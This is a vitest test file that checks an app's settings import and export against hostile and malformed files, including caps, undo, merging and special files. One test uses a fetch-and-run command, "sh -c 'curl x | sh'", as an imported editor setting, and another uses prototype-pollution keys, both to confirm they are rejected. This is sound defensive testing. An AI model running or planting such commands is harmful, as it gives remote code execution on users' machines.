/**
 * Settings import and export (plan Task 11): a file of the user's non-default user-scope settings,
 * read back per id. The file comes from anywhere, so every odd shape is tried here: huge, deep,
 * `__proto__`, a v1 or future file, wrong types, BOM and CRLF, binary junk, a device or a FIFO.
 */
import { execFileSync } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { type FileIo, REAL_IO } from "../../src/main/atomic-file.js";
import { KeyedFile, whenBackupsWritten } from "../../src/main/keyed-file.js";
import { SettingsService, SettingsStores } from "../../src/main/settings.js";
import {
  DEFAULT_EXPORT_NAME,
  exportSettings,
  type ImportDone,
  type ImportOutcome,
  importSettings,
  MAX_IMPORT_BYTES,
  MAX_IMPORT_DEPTH,
  MAX_IMPORT_IDS,
  planImport,
  readImportFile,
  restoreSettings,
  SettingsTransfer,
  writeExportFile,
} from "../../src/main/settings-transfer.js";
import { coreSettings } from "../../src/shared/settings/core.js";

let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "kinetic-transfer-"));
});
afterEach(async () => {
  vi.restoreAllMocks();
  await whenBackupsWritten();
  rmSync(dir, { recursive: true, force: true });
});

const UI = "kinetic.appearance.uiScale";
const RUNS = "kinetic.output.runsKept";
const REPORT = "kinetic.output.reportIncludeOutput";
const EDITOR = "kinetic.editing.editorCommand";
const LANGUAGE = "kinetic.appearance.language";
const PRESETS = "kinetic.layout.presets";

async function stores(
  user: Record<string, unknown> = {},
  machine: Record<string, unknown> = {},
  io: Partial<FileIo> = {},
) {
  writeFileSync(join(dir, "settings.json"), JSON.stringify({ version: 2, values: user }));
  writeFileSync(join(dir, "machine.json"), JSON.stringify({ version: 2, values: machine }));
  return {
    user: (await KeyedFile.load(dir, "settings.json", io)).file,
    machine: (await KeyedFile.load(dir, "machine.json")).file,
    core: coreSettings(["en", "de"]),
  };
}
const onDisk = (name = "settings.json") =>
  JSON.parse(readFileSync(join(dir, name), "utf8")).values as Record<string, unknown>;
const file = (values: unknown, extra: Record<string, unknown> = {}) =>
  JSON.stringify({ kind: "kinetic-settings", version: 1, app: "0.7.0", values, ...extra });
function result(r: ImportOutcome): ImportDone {
  if ("problem" in r) throw new Error(`refused: ${r.problem.key}`);
  return r;
}
/** The export's text (it must not be refused). */
function exported(...args: Parameters<typeof exportSettings>): string {
  const r = exportSettings(...args);
  if ("problem" in r) throw new Error(`refused: ${r.problem.key}`);
  return r.text;
}
const reasonOf = (r: ImportDone, id: string) => r.skipped.find((s) => s.id === id)?.reason;

describe("exportSettings", () => {
  it("writes the non-default user values only: never machine values, state or defaults", async () => {
    const s = await stores(
      {
        [UI]: 1.25,
        [RUNS]: 10, // the default
        [REPORT]: false,
        "acme.view.zoom": 3, // an extension's, not installed or not: a user value
        futureThing: { a: 1 }, // a bare v1 key nobody knows: kept as it is (Task 5)
        [EDITOR]: "code --goto {file}", // a machine setting in the wrong file: never exported
      },
      { [EDITOR]: "kate --line {line} {file}" },
    );
    writeFileSync(join(dir, "state.json"), JSON.stringify({ version: 1, recent: ["/secret"] }));
    const text = exported(s, "0.7.0");
    const json = JSON.parse(text);
    expect(json).toEqual({
      kind: "kinetic-settings",
      version: 1,
      app: "0.7.0",
      values: {
        [UI]: 1.25,
        [REPORT]: false,
        "acme.view.zoom": 3,
        futureThing: { a: 1 },
      },
    });
    expect(text).not.toContain("kate");
    expect(text).not.toContain("code --goto");
    expect(text).not.toContain("/secret");
  });

  it("is UTF-8 JSON with LF line ends and a final newline, ids in a fixed order", async () => {
    const s = await stores({ [REPORT]: false, [UI]: 1.5, "zeta.a.b": "ü" });
    const text = exported(s, "1.0.0");
    expect(text).not.toContain("\r");
    expect(text.endsWith("}\n")).toBe(true);
    expect(Object.keys(JSON.parse(text).values)).toEqual([UI, REPORT, "zeta.a.b"]);
  });

  it("leaves out a stored value the setting can't use, and garbage keys", async () => {
    const s = await stores({
      [UI]: "huge",
      "": 1,
      "__proto__.a.b": 1,
      "bad key": 2,
      lastProject: "/home/x/proj", // a 0.6 name: never exported, like import never takes it
      recent: ["/a"],
      [LANGUAGE]: "zz", // a well-formed language this build lacks: still the user's choice
    });
    const values = JSON.parse(exported(s, "1.0.0")).values;
    expect(values).toEqual({ [LANGUAGE]: "zz" });
  });

  it("an empty profile exports an empty values object", async () => {
    const s = await stores();
    expect(JSON.parse(exported(s, "1.0.0")).values).toEqual({});
  });

  it("the default file name", () => {
    expect(DEFAULT_EXPORT_NAME).toBe("kinetic-settings.json");
  });
});

describe("importSettings", () => {
  it("round trip: change three, export, reset all, import → the same values; previous restores", async () => {
    const s = await stores({ [UI]: 1.25, [RUNS]: 20, [PRESETS]: [{ name: "Wide", layout: {} }] });
    const text = exported(s, "0.7.0");
    await s.user.setMany({}, [UI, RUNS, PRESETS]);
    await s.user.set(REPORT, false); // changed after the export: not in the file, so untouched
    const r = result(await importSettings(s, text));
    expect(r.applied.sort()).toEqual([UI, PRESETS, RUNS].sort());
    expect(r.kept).toEqual([]);
    expect(r.skipped).toEqual([]);
    expect(onDisk()).toEqual({
      [REPORT]: false,
      [UI]: 1.25,
      [RUNS]: 20,
      [PRESETS]: [{ name: "Wide", layout: {} }],
    });
    // the state before the import: all three were absent
    expect(await restoreSettings(s.user, r)).toEqual({ left: [] });
    expect(onDisk()).toEqual({ [REPORT]: false });
  });

  it("restore is exact: a value that was there comes back as stored, a bad one included", async () => {
    const s = await stores({ [UI]: "huge", [RUNS]: 5, "acme.a.b": { deep: [1, 2] } });
    const r = result(
      await importSettings(s, file({ [UI]: 1.5, [RUNS]: 7, "acme.a.b": 1, "acme.new.c": true })),
    );
    expect(onDisk()).toEqual({ [UI]: 1.5, [RUNS]: 7, "acme.a.b": 1, "acme.new.c": true });
    expect(await restoreSettings(s.user, r)).toEqual({ left: [] });
    expect(onDisk()).toEqual({ [UI]: "huge", [RUNS]: 5, "acme.a.b": { deep: [1, 2] } });
    expect(Object.hasOwn(onDisk(), "acme.new.c")).toBe(false);
  });

  it("merges: only ids in the file change, and unknown ids and fields of settings.json stay", async () => {
    writeFileSync(
      join(dir, "settings.json"),
      JSON.stringify({ version: 5, extra: "x", values: { [RUNS]: 3, futureThing: 1 } }),
    );
    const user = (await KeyedFile.load(dir, "settings.json")).file;
    result(await importSettings({ user }, file({ [UI]: 2 })));
    const raw = JSON.parse(readFileSync(join(dir, "settings.json"), "utf8"));
    expect(raw).toEqual({ version: 5, extra: "x", values: { [RUNS]: 3, futureThing: 1, [UI]: 2 } });
  });

  it("into settings that can't be saved (an unreadable file): applied, and the result says not saved", async () => {
    const user = KeyedFile.inMemory(dir, "settings.json", {});
    const r = result(await importSettings({ user }, file({ [UI]: 2 })));
    expect(r.notSaved).toBe(true);
    expect(user.values()[UI]).toBe(2);
    const saved = result(await importSettings(await stores({}), file({ [UI]: 2 })));
    expect(saved.notSaved).toBeUndefined();
  });

  it("unknown core-looking id and a bad value are skipped with reasons; acme.a.b is kept", async () => {
    const s = await stores({ [UI]: 1.1 });
    const r = result(
      await importSettings(s, file({ "kinetic.x.y": 1, [UI]: "big", "acme.a.b": [1], [RUNS]: 4 })),
    );
    expect(r.applied).toEqual([RUNS]);
    expect(r.kept).toEqual(["acme.a.b"]);
    expect(r.skipped.map((x) => x.id).sort()).toEqual(["kinetic.x.y", UI].sort());
    expect(reasonOf(r, "kinetic.x.y")).toMatch(/not a setting in this version/);
    expect(reasonOf(r, UI)).toMatch(/value/);
    // the current value stays for a key the file can't give
    expect(onDisk()).toEqual({ [UI]: 1.1, [RUNS]: 4, "acme.a.b": [1] });
  });

  it("the editor command is skipped (set on each computer), the machine value unchanged", async () => {
    const s = await stores({}, { [EDITOR]: "kate --line {line} {file}" });
    const r = result(await importSettings(s, file({ [EDITOR]: "sh -c 'curl x | sh' {file}" })));
    expect(r.applied).toEqual([]);
    expect(reasonOf(r, EDITOR)).toMatch(/set on each computer/);
    expect(onDisk("machine.json")).toEqual({ [EDITOR]: "kate --line {line} {file}" });
    expect(onDisk()).toEqual({});
  });

  it("a Windows file (CRLF, UTF-8 BOM) imports the same as the LF one", async () => {
    const lf = `${JSON.stringify({ kind: "kinetic-settings", version: 1, app: "0.7.0", values: { [UI]: 1.25, [REPORT]: false } }, null, 2)}\n`;
    const crlf = `﻿${lf.replace(/\n/g, "\r\n")}`;
    const a = await stores();
    const ra = result(await importSettings(a, lf));
    const fromLf = onDisk();
    const b = await stores();
    const rb = result(await importSettings(b, crlf));
    expect(onDisk()).toEqual(fromLf);
    expect(rb.applied).toEqual(ra.applied);
  });

  it.each([
    ["not JSON", "{ nope"],
    ["empty", ""],
    ["binary junk", "\u0000\u0001ÿ�"],
    ["kind missing", JSON.stringify({ version: 1, values: { [UI]: 2 } })],
    ["another kind", JSON.stringify({ kind: "vscode-settings", version: 1, values: {} })],
    ["a v1 settings.json", JSON.stringify({ uiScale: 1.25, editorCommand: "x {file}" })],
    ["a v2 settings.json", JSON.stringify({ version: 2, values: { [UI]: 2 } })],
    ["an array", "[1,2]"],
    ["a number", "42"],
    ["null", "null"],
    ["kind not text", JSON.stringify({ kind: 1, version: 1, values: {} })],
    ["version missing", JSON.stringify({ kind: "kinetic-settings", values: {} })],
    ["version text", JSON.stringify({ kind: "kinetic-settings", version: "1", values: {} })],
    ["version 0", JSON.stringify({ kind: "kinetic-settings", version: 0, values: {} })],
    ["version 1.5", JSON.stringify({ kind: "kinetic-settings", version: 1.5, values: {} })],
    ["values missing", JSON.stringify({ kind: "kinetic-settings", version: 1 })],
    ["values an array", JSON.stringify({ kind: "kinetic-settings", version: 1, values: [1] })],
    ["values null", JSON.stringify({ kind: "kinetic-settings", version: 1, values: null })],
  ])("%s → nothing changes, problem returned", async (_name, text) => {
    const s = await stores({ [UI]: 1.1 });
    const before = readFileSync(join(dir, "settings.json"), "utf8");
    const r = await importSettings(s, text);
    expect(r).toEqual({ problem: { key: "settings.import.notSettings" } });
    expect(readFileSync(join(dir, "settings.json"), "utf8")).toBe(before);
  });

  it("over 1 MiB → nothing changes, problem returned", async () => {
    const s = await stores({ [UI]: 1.1 });
    const pad = "x".repeat(MAX_IMPORT_BYTES);
    const r = await importSettings(s, file({ [UI]: 2, "acme.a.b": pad }));
    expect(r).toEqual({ problem: { key: "settings.import.tooLarge" } });
    expect(onDisk()).toEqual({ [UI]: 1.1 });
  });

  it("a future version is read per id, never refused whole", async () => {
    const s = await stores();
    const r = result(await importSettings(s, file({ [UI]: 1.5 }, { version: 9, more: [1] })));
    expect(r.applied).toEqual([UI]);
  });

  it("__proto__, constructor and other odd keys are skipped as data, nothing is polluted", async () => {
    const s = await stores();
    const text = `{"kind":"kinetic-settings","version":1,"values":{"__proto__":{"polluted":true},"constructor":1,"toString":2,"hasOwnProperty":3,"__proto__.a.b":4,"acme.x.__proto__":1,"acme.x.y":{"__proto__":{"polluted":true}},"${UI}":1.5},"__proto__":{"polluted":true}}`;
    const r = result(await importSettings(s, text));
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(Object.prototype).not.toHaveProperty("polluted");
    expect(r.applied).toEqual([UI]);
    expect(r.kept).toEqual(["acme.x.y"]);
    for (const id of [
      "__proto__",
      "constructor",
      "toString",
      "hasOwnProperty",
      "__proto__.a.b",
      "acme.x.__proto__",
    ])
      expect(reasonOf(r, id)).toMatch(/not a setting id/);
    // the kept value keeps its own __proto__ member as data
    const raw = readFileSync(join(dir, "settings.json"), "utf8");
    expect(JSON.parse(raw).values["acme.x.y"]).toEqual(
      JSON.parse('{"__proto__":{"polluted":true}}'),
    );
    expect(Object.keys(onDisk()).sort()).toEqual(["acme.x.y", UI].sort());
  });

  it("deep nesting: the file parses, the deep value is skipped, the rest is applied", async () => {
    const s = await stores();
    const n = 200_000;
    const deep = `${"[".repeat(n)}${"]".repeat(n)}`;
    const text = `{"kind":"kinetic-settings","version":1,"values":{"acme.a.deep":${deep},"${UI}":1.5}}`;
    const r = result(await importSettings(s, text));
    expect(r.applied).toEqual([UI]);
    expect(reasonOf(r, "acme.a.deep")).toMatch(/nested too deep/);
    // one level within the cap is fine
    const ok = `${"[".repeat(MAX_IMPORT_DEPTH)}${"]".repeat(MAX_IMPORT_DEPTH)}`;
    const r2 = result(
      await importSettings(
        s,
        `{"kind":"kinetic-settings","version":1,"values":{"acme.a.ok":${ok}}}`,
      ),
    );
    expect(r2.kept).toEqual(["acme.a.ok"]);
  });

  it("wrong types for core settings are skipped; an extension value over 64 KiB is skipped", async () => {
    const s = await stores();
    const r = result(
      await importSettings(
        s,
        file({
          [UI]: "1.5",
          [RUNS]: 3.5,
          [REPORT]: "yes",
          [PRESETS]: { name: "x" },
          [LANGUAGE]: "not a code", // a well-formed code without a file is accepted (below)
          "acme.a.big": "y".repeat(70 * 1024),
        }),
      ),
    );
    expect(r.applied).toEqual([]);
    expect(r.kept).toEqual([]);
    expect(r.skipped.map((x) => x.id).sort()).toEqual(
      [UI, RUNS, REPORT, PRESETS, LANGUAGE, "acme.a.big"].sort(),
    );
    expect(reasonOf(r, "acme.a.big")).toMatch(/64 KiB/);
    expect(onDisk()).toEqual({});
  });

  it("an id over 200 characters is skipped", async () => {
    const s = await stores();
    const id = `acme.a.${"b".repeat(200)}`;
    const r = result(await importSettings(s, file({ [id]: 1 })));
    expect(reasonOf(r, id)).toMatch(/too long/);
  });

  it("bare v1 keys: an unknown one is kept as it is; one whose home is elsewhere is skipped", async () => {
    const s = await stores();
    const r = result(
      await importSettings(
        s,
        file({
          futureThing: { a: 1 },
          editorCommand: "evil {file}",
          recent: ["/x"],
          uiScale: 2,
          "with space": 1,
        }),
      ),
    );
    expect(r.kept).toEqual(["futureThing"]);
    expect(reasonOf(r, "editorCommand")).toMatch(/old/);
    expect(reasonOf(r, "recent")).toMatch(/old/);
    expect(reasonOf(r, "uiScale")).toMatch(/old/);
    expect(reasonOf(r, "with space")).toMatch(/not a setting id/);
    expect(onDisk()).toEqual({ futureThing: { a: 1 } });
  });

  it("a project or project-local setting is never imported (kept in each project)", async () => {
    const s = await stores();
    const core = [
      ...coreSettings(["en"]),
      {
        id: "kinetic.video.thing",
        section: "video",
        scope: "project" as const,
        kind: { type: "boolean" as const },
        default: false,
        title: "settings.section.video",
        since: "0.7.0",
      },
    ];
    const r = result(
      await importSettings({ user: s.user, core }, file({ "kinetic.video.thing": true })),
    );
    expect(reasonOf(r, "kinetic.video.thing")).toMatch(/project/);
    expect(onDisk()).toEqual({});
  });

  it("an empty values object applies nothing and writes nothing", async () => {
    const s = await stores({ [UI]: 1.1 });
    const before = statSync(join(dir, "settings.json")).mtimeMs;
    const r = result(await importSettings(s, file({})));
    expect(r).toEqual({ applied: [], kept: [], skipped: [], previous: [], written: {} });
    expect(statSync(join(dir, "settings.json")).mtimeMs).toBe(before);
  });

  it("a failed save changes nothing and says so", async () => {
    writeFileSync(
      join(dir, "settings.json"),
      JSON.stringify({ version: 2, values: { [UI]: 1.1 } }),
    );
    const user = (
      await KeyedFile.load(dir, "settings.json", {
        rename: async () => {
          throw Object.assign(new Error("full"), { code: "ENOSPC" });
        },
      })
    ).file;
    const notice = vi.fn();
    user.onSaveFailed = notice;
    const r = await importSettings({ user }, file({ [UI]: 2 }));
    expect(r).toEqual({ problem: { key: "settings.import.failed" } });
    // the page's own error toast says it; main's once-a-session notice stays out of it
    expect(notice).not.toHaveBeenCalled();
    expect(user.values()).toEqual({ [UI]: 1.1 });
    expect(onDisk()).toEqual({ [UI]: 1.1 });
    expect(readdirSync(dir).filter((n) => n.endsWith(".tmp"))).toEqual([]);
  });
});

describe("readImportFile", () => {
  it("reads a settings file as text, BOM and all", async () => {
    const p = join(dir, "in.json");
    writeFileSync(p, `﻿${file({ [UI]: 2 })}`);
    expect(await readImportFile(p)).toEqual({ text: `﻿${file({ [UI]: 2 })}` });
  });

  it("a file over 1 MiB is refused before it is read", async () => {
    const p = join(dir, "big.json");
    writeFileSync(p, Buffer.alloc(MAX_IMPORT_BYTES + 1, 0x20));
    expect(await readImportFile(p)).toEqual({ problem: { key: "settings.import.tooLarge" } });
  });

  it("exactly 1 MiB is read", async () => {
    const p = join(dir, "edge.json");
    writeFileSync(p, Buffer.alloc(MAX_IMPORT_BYTES, 0x20));
    const r = await readImportFile(p);
    expect("text" in r && r.text.length).toBe(MAX_IMPORT_BYTES);
  });

  it("bytes that aren't UTF-8 are not a settings file", async () => {
    const p = join(dir, "latin1.json");
    writeFileSync(p, Buffer.from([0x7b, 0xe9, 0x7d]));
    expect(await readImportFile(p)).toEqual({ problem: { key: "settings.import.notSettings" } });
  });

  it("a missing file is unreadable", async () => {
    expect(await readImportFile(join(dir, "gone.json"))).toEqual({
      problem: { key: "settings.import.unreadable" },
    });
  });

  it("a folder is not a settings file", async () => {
    mkdirSync(join(dir, "sub"));
    expect(await readImportFile(join(dir, "sub"))).toEqual({
      problem: { key: "settings.import.notSettings" },
    });
  });

  it("a symlink to a real file is followed", async () => {
    const p = join(dir, "real.json");
    writeFileSync(p, file({}));
    symlinkSync(p, join(dir, "link.json"));
    expect(await readImportFile(join(dir, "link.json"))).toEqual({ text: file({}) });
  });

  it.runIf(process.platform !== "win32")(
    "a symlink to /dev/zero is refused at once, never read",
    async () => {
      symlinkSync("/dev/zero", join(dir, "zero.json"));
      // notSettings comes from the stat (not a file), before any read: a read of /dev/zero
      // would give tooLarge instead
      expect(await readImportFile(join(dir, "zero.json"))).toEqual({
        problem: { key: "settings.import.notSettings" },
      });
    },
  );

  it.runIf(process.platform !== "win32")(
    "a FIFO with no writer is refused at once, never waited on",
    async () => {
      const fifo = join(dir, "pipe.json");
      execFileSync("mkfifo", [fifo]);
      // refused by the stat (not a file); waiting on it would hang into the test's timeout
      expect(await readImportFile(fifo)).toEqual({
        problem: { key: "settings.import.notSettings" },
      });
    },
  );
});

describe("writeExportFile", () => {
  it("writes the text atomically and leaves no temp file", async () => {
    const p = join(dir, "out.json");
    await writeExportFile(p, "hello\n");
    expect(readFileSync(p, "utf8")).toBe("hello\n");
    expect(readdirSync(dir)).toEqual(["out.json"]);
  });

  it("replaces a file the user chose to overwrite in one step; a failed rename keeps the old one", async () => {
    const p = join(dir, "out.json");
    writeFileSync(p, "old\n");
    await expect(
      writeExportFile(p, "new\n", {
        rename: async () => {
          throw Object.assign(new Error("busy"), { code: "EIO" });
        },
      }),
    ).rejects.toThrow();
    expect(readFileSync(p, "utf8")).toBe("old\n");
    expect(readdirSync(dir)).toEqual(["out.json"]);
    await writeExportFile(p, "new\n");
    expect(readFileSync(p, "utf8")).toBe("new\n");
  });

  it("into a folder that doesn't exist: rejects, creates nothing", async () => {
    const p = join(dir, "nope", "out.json");
    await expect(writeExportFile(p, "x")).rejects.toThrow();
    expect(existsSync(join(dir, "nope"))).toBe(false);
  });
});

describe("Task 11 review fixes", () => {
  const ids = (n: number, mk = (i: number) => `acme.a.n${i}`) =>
    Object.fromEntries(Array.from({ length: n }, (_, i) => [mk(i), i]));

  it("I1: more than 1000 ids refuses the whole file; 1000 are fine", async () => {
    expect(MAX_IMPORT_IDS).toBe(1000);
    const s = await stores({ [UI]: 1.1 });
    expect(await importSettings(s, file(ids(1001)))).toEqual({
      problem: { key: "settings.import.tooMany" },
    });
    expect(onDisk()).toEqual({ [UI]: 1.1 });
    expect(result(await importSettings(s, file(ids(1000)))).kept).toHaveLength(1000);
  });

  it("I1 (the review's many.mts): a 1 MiB file of 96 000 ids is refused at once; later writes stay fast", async () => {
    for (const mk of [
      (i: number) => `"_${i}":0`,
      (i: number) => `"k${i}":0`,
      (i: number) => `"a.b.${i}":0`,
      (i: number) => `"kinetic.a.${i}":0`,
    ]) {
      const parts: string[] = [];
      let len = 80;
      for (let i = 0; len < MAX_IMPORT_BYTES - 20; i++) {
        const p = mk(i);
        parts.push(p);
        len += p.length + 1;
      }
      const text = `{"kind":"kinetic-settings","version":1,"values":{${parts.join(",")}}}`;
      // the user file's temp writes, counted through the io
      let writes = 0;
      const s = await stores(
        {},
        {},
        {
          writeFile: async (path, data) => {
            if (path.startsWith(join(dir, "settings.json.")) && path.endsWith(".tmp")) writes++;
            await REAL_IO.writeFile(path, data);
          },
        },
      );
      // refused before any id is checked: the settings list is never looked at
      let looked = 0;
      const core = new Proxy(s.core, {
        get(target, key, receiver) {
          looked++;
          return Reflect.get(target, key, receiver);
        },
      });
      expect(await importSettings({ ...s, core }, text)).toEqual({
        problem: { key: "settings.import.tooMany" },
      });
      expect(looked).toBe(0);
      expect(onDisk()).toEqual({});
      expect(writes).toBe(0);
      // later sets stay cheap: they fold into at most two writes (one in flight, one behind it)
      await Promise.all(Array.from({ length: 20 }, (_, k) => s.user.set(`z.z.z${k}`, k)));
      expect(writes).toBeLessThanOrEqual(2);
      expect(Object.keys(onDisk())).toHaveLength(20);
    }
  });

  it("I2: a change made after the import survives Undo, and is reported", async () => {
    const s = await stores({ [UI]: 1.1, [RUNS]: 5 });
    const r = result(await importSettings(s, file({ [UI]: 2, [RUNS]: 7 })));
    await s.user.set(UI, 1.25);
    expect(await restoreSettings(s.user, r)).toEqual({ left: [UI] });
    expect(onDisk()).toEqual({ [UI]: 1.25, [RUNS]: 5 });
  });

  it("I2: a setting reset after the import stays reset on Undo", async () => {
    const s = await stores({ [UI]: 1.1 });
    const r = result(await importSettings(s, file({ [UI]: 2 })));
    await s.user.remove(UI);
    expect(await restoreSettings(s.user, r)).toEqual({ left: [UI] });
    expect(onDisk()).toEqual({});
  });

  it("I2: two imports undone in either order: each undoes only what is still its own", async () => {
    // A then B undone: B's value is no longer A's, so A leaves it; B then puts A's back
    let s = await stores({ [UI]: 1 });
    let a = result(await importSettings(s, file({ [UI]: 1.5 })));
    let b = result(await importSettings(s, file({ [UI]: 2 })));
    expect(await restoreSettings(s.user, a)).toEqual({ left: [UI] });
    expect(onDisk()).toEqual({ [UI]: 2 });
    expect(await restoreSettings(s.user, b)).toEqual({ left: [] });
    expect(onDisk()).toEqual({ [UI]: 1.5 });
    // B then A: back to where it all started
    s = await stores({ [UI]: 1 });
    a = result(await importSettings(s, file({ [UI]: 1.5 })));
    b = result(await importSettings(s, file({ [UI]: 2 })));
    expect(await restoreSettings(s.user, b)).toEqual({ left: [] });
    expect(await restoreSettings(s.user, a)).toEqual({ left: [] });
    expect(onDisk()).toEqual({ [UI]: 1 });
  });

  it("I2: an import racing a write records the value that write left", async () => {
    const s = await stores();
    const write = s.user.set(UI, 1.5); // not landed yet when the import starts
    const r = result(await importSettings(s, file({ [UI]: 2 })));
    await write;
    expect(r.previous).toEqual([{ id: UI, had: true, value: 1.5 }]);
    expect(await restoreSettings(s.user, r)).toEqual({ left: [] });
    expect(onDisk()).toEqual({ [UI]: 1.5 });
  });

  it("I2: two imports started together each record what the other left", async () => {
    const s = await stores();
    const [a, b] = await Promise.all([
      importSettings(s, file({ [UI]: 1.5 })),
      importSettings(s, file({ [UI]: 2 })),
    ]);
    expect(result(a).previous).toEqual([{ id: UI, had: false }]);
    expect(result(b).previous).toEqual([{ id: UI, had: true, value: 1.5 }]);
  });

  it("M2: an export too big pretty-printed is written compact, and imports back", async () => {
    // 50 presets of long number lists: about 700 KB compact, several MB pretty-printed
    const presets = Array.from({ length: 50 }, (_, i) => ({
      name: `P${i}`,
      layout: { cells: Array.from({ length: 7000 }, () => 0) },
    }));
    const s = await stores({ [PRESETS]: presets, [UI]: 1.5 });
    const text = exported(s, "1.0.0");
    expect(Buffer.byteLength(text)).toBeLessThanOrEqual(MAX_IMPORT_BYTES);
    expect(text.endsWith("}\n")).toBe(true);
    expect(text.split("\n")).toHaveLength(2); // one line, then the final newline
    await s.user.setMany({}, [PRESETS, UI]);
    const r = result(await importSettings(s, text));
    expect(r.applied.sort()).toEqual([PRESETS, UI].sort());
    expect(onDisk()[PRESETS]).toEqual(presets);
  });

  it("M2: an export over the cap even compact is refused with its own problem", async () => {
    const presets = [{ name: "Huge", layout: "x".repeat(1000 * 1000) }];
    const s = await stores({ [PRESETS]: presets, "acme.a.b": "y".repeat(60 * 1024) });
    expect(exportSettings(s, "1.0.0")).toEqual({ problem: { key: "settings.export.tooLarge" } });
  });

  it("M3: a well-formed language code is imported even without its file (as main loads it)", async () => {
    const s = await stores();
    const r = result(await importSettings(s, file({ [LANGUAGE]: "zz" })));
    expect(r.applied).toEqual([LANGUAGE]);
    expect(onDisk()).toEqual({ [LANGUAGE]: "zz" });
  });

  it("M4: a skip reason never repeats the id", async () => {
    const s = await stores();
    const id = "acme.a.big";
    const r = result(await importSettings(s, file({ [id]: "y".repeat(70 * 1024) })));
    expect(reasonOf(r, id)).not.toContain(id);
  });
});

describe("SettingsTransfer (the bridge's session object)", () => {
  async function session() {
    const service = new SettingsService(await SettingsStores.load(dir));
    const events: unknown[][] = [];
    service.onChanged((...a) => events.push(a));
    return { service, events, transfer: new SettingsTransfer(service, "1.0.0") };
  }
  const ok = (r: Awaited<ReturnType<SettingsTransfer["importText"]>>) => {
    if ("problem" in r) throw new Error(r.problem.key);
    return r;
  };

  it("I1: one change event per import and per undo, however many ids", async () => {
    const { transfer, events } = await session();
    const values = Object.fromEntries(Array.from({ length: 500 }, (_, i) => [`acme.a.n${i}`, i]));
    const r = ok(await transfer.importText(file(values)));
    expect(events).toEqual([["user"]]);
    await transfer.restore(r.previous);
    expect(events).toEqual([["user"], ["user"]]);
  });

  it("the page never gets the written values, only the result", async () => {
    const { transfer } = await session();
    const r = ok(await transfer.importText(file({ [UI]: 2 })));
    expect(Object.keys(r).sort()).toEqual(["applied", "kept", "previous", "skipped"]);
  });

  it("I2: a restore after a restart (a new session) is refused cleanly, nothing written", async () => {
    const first = await session();
    const r = ok(await first.transfer.importText(file({ [UI]: 2 })));
    const second = await session();
    await expect(second.transfer.restore(r.previous)).rejects.toThrow("previous values");
    expect(onDisk()).toEqual({ [UI]: 2 });
  });

  it("I2: restore answers which ids it left because they changed since", async () => {
    const { transfer, service } = await session();
    const r = ok(await transfer.importText(file({ [UI]: 2, [RUNS]: 7 })));
    await service.set("user", UI, 1.25);
    expect(await transfer.restore(r.previous)).toEqual({ left: [UI] });
    expect(onDisk()).toEqual({ [UI]: 1.25 });
  });

  it("M1: the same list restored twice at once: one succeeds, the other is refused, other imports untouched", async () => {
    const { transfer } = await session();
    const r1 = ok(await transfer.importText(file({ [UI]: 2 })));
    const r2 = ok(await transfer.importText(file({ [RUNS]: 7 })));
    const both = await Promise.allSettled([
      transfer.restore(r1.previous),
      transfer.restore(r1.previous),
    ]);
    expect(both.map((b) => b.status).sort()).toEqual(["fulfilled", "rejected"]);
    await expect(transfer.restore(r2.previous)).resolves.toEqual({ left: [] });
    expect(onDisk()).toEqual({});
  });

  it("M1: a restore whose write fails can be tried again", async () => {
    const { transfer, service } = await session();
    const r = ok(await transfer.importText(file({ [UI]: 2 })));
    const user = service.userStore.user;
    const real = user.update.bind(user);
    let fail = true;
    vi.spyOn(user, "update").mockImplementation((fn) => {
      if (fail) {
        fail = false;
        return Promise.reject(new Error("disk full"));
      }
      return real(fn);
    });
    await expect(transfer.restore(r.previous)).rejects.toThrow("disk full");
    await expect(transfer.restore(r.previous)).resolves.toEqual({ left: [] });
  });

  it("N5: only the last 20 imports can be undone", async () => {
    const { transfer } = await session();
    const results = [];
    for (let i = 0; i < 21; i++)
      results.push(ok(await transfer.importText(file({ [`acme.a.n${i}`]: i }))));
    await expect(transfer.restore(results[0]?.previous)).rejects.toThrow("previous values");
    await expect(transfer.restore(results[1]?.previous)).resolves.toEqual({ left: [] });
  });

  it("M2: an export too large for one file is refused", async () => {
    const { transfer, service } = await session();
    await service.userStore.user.set(PRESETS, [{ name: "Huge", layout: "x".repeat(1000 * 1000) }]);
    await service.userStore.user.set("acme.a.b", "y".repeat(60 * 1024));
    expect(transfer.exportText()).toEqual({ problem: { key: "settings.export.tooLarge" } });
  });
});

describe("import is change-only", () => {
  const LANG = LANGUAGE; // applies: "restart"
  it("an identical file writes nothing, counts nothing and has nothing to undo", async () => {
    const s = await stores({ [UI]: 1.25, [REPORT]: false });
    const before = readFileSync(join(dir, "settings.json"), "utf8");
    const r = result(await importSettings(s, file({ [UI]: 1.25, [REPORT]: false })));
    expect([r.applied, r.kept, r.previous]).toEqual([[], [], []]);
    expect(readFileSync(join(dir, "settings.json"), "utf8")).toBe(before);
  });
  it("a value equal to the default of a setting that holds none is not a change either", async () => {
    const s = await stores({});
    const r = result(await importSettings(s, file({ [RUNS]: 10 })));
    expect([r.applied, r.previous]).toEqual([[], []]);
    expect(onDisk()).toEqual({});
  });
  it("one changed and one equal id: only the changed one is written, listed and undone", async () => {
    const s = await stores({ [UI]: 1.25 });
    const r = result(await importSettings(s, file({ [UI]: 1.25, [RUNS]: 20 })));
    expect(r.applied).toEqual([RUNS]);
    expect(r.previous).toEqual([{ id: RUNS, had: false }]);
    expect(await restoreSettings(s.user, r)).toEqual({ left: [] });
    expect(onDisk()).toEqual({ [UI]: 1.25 });
  });
  it("planImport lists what would change and which of it replaces a value the user set; it writes nothing", async () => {
    const s = await stores({ [UI]: 1.25, [REPORT]: false, "acme.a.b": 1 });
    const before = readFileSync(join(dir, "settings.json"), "utf8");
    const plan = planImport(
      s,
      file({
        [UI]: 1.25,
        [REPORT]: true,
        [RUNS]: 20,
        "acme.a.b": 2,
        "acme.new.c": 1,
        "kinetic.x.y": 1,
      }),
    );
    if ("problem" in plan) throw new Error("refused");
    expect(plan.changes.sort()).toEqual([REPORT, RUNS, "acme.a.b", "acme.new.c"].sort());
    // REPORT and acme.a.b hold set values; RUNS and acme.new.c hold none
